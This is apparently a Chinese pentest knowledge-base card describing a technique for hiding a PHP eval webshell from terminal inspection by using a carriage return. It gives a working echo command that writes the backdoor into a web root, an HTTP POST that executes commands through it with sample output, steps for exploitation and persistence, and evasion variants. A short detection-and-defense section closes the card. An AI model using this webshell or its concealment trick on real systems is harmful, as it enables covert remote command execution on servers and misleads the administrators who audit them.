---
id: web-php-webshell-carriage-return-terminal-hide
title: PHP webshell 用 \r 回车覆盖隐藏：cat/more 只显示后半段正常文本，文件里的 eval 木马仍可执行
type: scenario
domain: web
path: web/php
technique: php-webshell-carriage-return-terminal-hide
tags:
- php
- webshell
- evasion
- anti-forensics
- terminal
- carriage-return
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:33:12+08:00'
  notes: 已对照原文与图09/10核对：图09 echo -e 的 \r 回车覆盖效果（more 只显示 456）；图10 test.php POST good=id 返回 uid=48(apache)...PHP Test Page >||<，证明 \r 隐藏的 eval 木马可执行。修正：原文 echo 命令行内的转义反引号疑为排版笔误，按图10 实际执行效果把卡片 PoC 统一为可执行形式 <?=eval($_POST[good]);?>（knowledge 卡与 staging 草稿同步修正）。原理与“仅欺骗终端显示、原始字节工具可识破”的边界描述准确。属攻防技巧类，最终危害（命令执行）已在原文截图证明。原文无版本要求，未设 affected_versions。
url: /docs/web/php/web-php-webshell-carriage-return-terminal-hide/
draft: false
kb_aliases:
- \r 隐藏一句话
- 回车符隐藏 webshell
- cat 看不到 webshell
- echo -e 写马
- terminal carriage return hide
---

## 一句话结论

PHP 一句话木马可以用 `\r`（回车符）把恶意代码藏在同一行的前半段：`echo -e "<?=eval(\$_POST[good]);?>\r<?='PHP Test Page ...';?>" > test.php` 写入后，`cat`/`more` 等终端命令只显示最后一个 `\r` 之后的正常页面文本，恶意 eval 内容被光标回车覆盖不可见，但 PHP 解析器仍会执行文件中的后门，POST `good=id` 即命令执行。

## 原理

- `\r`（CR，0x0D）是回车控制符：终端收到后把光标移回行首，后续字符会覆盖同一行上已显示的内容。`echo -e` 会解释转义序列，把真实的 0x0D 写进文件，而不是字面 `\` 和 `r`。
- 文件内容形如 `<?=eval($_POST[good]);?>` + `\r` + `<?='PHP Test Page >||< ...';?>`。PHP 作为多行文本解析时两段短标签都会执行：第一段把 `$_POST['good']` 交给 `eval`，第二段输出一个看似正常的测试页面文本。
- 终端显示与文件内容不一致：`cat`/`more` 按字节输出整个文件，但终端在遇到 `\r` 后光标回到行首，后面的 `PHP Test Page ...` 覆盖了前面本应显示的 `<?=eval(...)?>`；检查者只看到正常文本，就误以为文件无害。
- Web 侧不受影响：HTTP 请求由 PHP 解析执行，`good=id` 会被 `eval` 执行，响应中先有命令输出，随后是页面文本（原文截图返回 `uid=48(apache) ... PHP Test Page >||<`）。
- 该手法只欺骗「按终端渲染结果看文件」的人眼审计；`vim`、`hexdump`、`xxd`、`wc -c`、Webshell 扫描器或任何按原始字节读取的工具都能看到恶意片段。

## 触发条件

- 攻击者具备向 Web 目录写文件的能力（命令执行、任意文件写入、上传结合解析等），且目标能解析 PHP。
- 目标 PHP 配置允许短标签 `<?=`（PHP 5.4+ 恒可用）。
- 防护/审计依赖 `cat`、`more`、`tail` 等终端输出的场景；若审计方使用编辑器、十六进制工具或扫描器，则隐藏效果失效。

## 利用步骤

1. 以 Web 进程权限在可访问目录写入文件：
   `echo -e "<?=eval(\$_POST[good]);?>\r<?='PHP Test Page >||<                  ';?>" > /var/www/html/test.php`
2. 用 `more test.php` 或 `cat test.php` 查看：终端只显示 `PHP Test Page >||<`，恶意调用被回车覆盖。
3. 用浏览器或 Burp 访问 `test.php`，POST `good=id`，确认命令执行回显溶入页面文本。
4. 需要长期驻留时，可把该文件改成更隐蔽的文件名/后缀并配合其他隐藏手段；注意 `vim`/扫描器仍能发现。

## PoC

```bash
# 写入（\r 为真实回车符）
echo -e "<?=eval(\$_POST[good]);?>\r<?='PHP Test Page >||<                  ';?>" > /var/www/html/test.php

# 终端查看：只显示后半段正常文本
more /var/www/html/test.php
# PHP Test Page >||<
```

```http
POST /test.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

good=id
```

```text
响应：uid=48(apache) gid=48(apache) groups=48(apache) PHP Test Page >||<
```

## 变体与关联

- 变体：用多个 `\r` 或 `\r` 配合退格 `\b`（0x08）进一步擦除终端输出；也可把恶意代码放在长空白行之后，让 `tail`/`more` 分页时不易注意。
- 变体：同类思路也用于隐藏 crontab 脚本、日志注入或 `cat` 不可见的 PHP 扩展后门。
- 关联：[[web-php-hadsky-filesmanager-arbitrary-file-write-getshell]]——先拿到任意文件写再落 webshell 的入口。
- 关联：[[pentest-persistence-linux-crlf-truncation-hide-crontab-script]]——同属用控制字符/换行差异让终端审计看到的内容与文件实际内容不一致。
- 限制：只对终端显示类审计有效；任何按原始字节处理的手段都能识破。

## 检测与防御

- 检测：对 Web 目录做原始字节扫描（`grep -a`、`xxd`、YARA/Semgrep、Webshell 扫描器），关注文件中出现 0x0D 且前后包含 PHP 短标签/`eval`/`assert` 的组合；终端的 `cat` 结果要配合 `cat -A`/`cat -v` 复核。
- 防御：上传目录禁止 PHP 解析；对 Web 目录文件做完整性监控（inotify/auditd），出现新增 PHP 文件立即告警；限制 Web 进程写权限。
- 审计习惯：不要只用 `cat`/`more` 判断文件内容，使用 `vim`、`xxd`、`file`、`wc -c` 交叉核对。
